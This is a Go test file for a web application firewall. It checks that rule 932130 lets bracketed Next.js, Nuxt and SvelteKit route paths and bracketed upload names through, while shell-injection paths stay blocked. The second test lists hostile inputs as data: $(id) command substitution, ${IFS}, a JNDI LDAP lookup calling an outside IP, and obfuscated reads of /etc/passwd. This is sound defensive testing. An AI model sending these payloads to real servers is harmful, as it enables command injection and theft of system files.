package main

import "testing"

// CRS 4.25 also looks for shell patterns in the path. For 932130 the file name of a dynamic
// Next.js route, /app/[slug]/page.js, is such a pattern, so a site would have lost those pages.
func TestBracketsInPathAreNotShell(t *testing.T) {
	paths := []string{
		"/_next/static/chunks/app/%5Bslug%5D/page-0a1b2c3d4e5f6789.js",
		"/_next/static/chunks/app/[slug]/page-0a1b2c3d4e5f6789.js",
		"/_next/static/chunks/app/(dashboard)/siswa/%5Bid%5D/page-0a1b2c3d.js",
		"/_next/static/chunks/app/@modal/(.)foto/%5Bid%5D/page-0a1b2c3d.js",
		"/_next/static/chunks/app/(..)foto/%5Bid%5D/page-0a1b2c3d.js",
		"/_next/static/chunks/pages/%5B%5B...slug%5D%5D-0a1b2c3d.js",
		"/_next/static/chunks/src_app_%5Bslug%5D_page_tsx_0a1b2c._.js",
		"/_nuxt/%5Bslug%5D.0a1b2c3d.js",
		"/_app/immutable/entry/%5Bslug%5D/+page.svelte-0a1b2c.js",
		"/uploads/Foto%5B1%5D.jpg",
		"/uploads/Laporan%5Bfinal%5D.pdf",
		"/uploads/%5B2026%5D%20Kalender%20Akademik.pdf",
	}
	for _, policy := range []string{"basic", "standard", "strict"} {
		for _, p := range paths {
			if h := probeHeaders(t, policy, p, nil); h.block || len(h.rules) > 0 {
				t.Errorf("%s %s: blocked %v, rules %v", policy, p, h.block, h.rules)
			}
		}
	}
}

// Everything else that 932130 looks for in a path, and the brackets outside the path, stay.
func TestShellInPathStaysBlocked(t *testing.T) {
	for _, p := range []string{
		"/uploads/$(id).jpg",
		"/uploads/%24%28id%29.jpg",
		"/uploads/$%5C(id).jpg",
		"/uploads/%24%7BIFS%7D.jpg",
		"/%24%7Bjndi:ldap://198.51.100.7/a%7D",
		"/uploads/$%5B2+2%5D.jpg",
		"/uploads/%3C(id).jpg",
		"/app/%5Bslug%5D/$(id)",
		"/cari?q=/e%5Bt%5Dc/passwd",
		"/cari?q=/bin/c%5Ba%5Dt%20/etc/hosts",
	} {
		h := probeHeaders(t, "standard", p, nil)
		if !h.block || !containsStr(h.rules, "932130") {
			t.Errorf("%s: blocked %v, rules %v", p, h.block, h.rules)
		}
	}
}
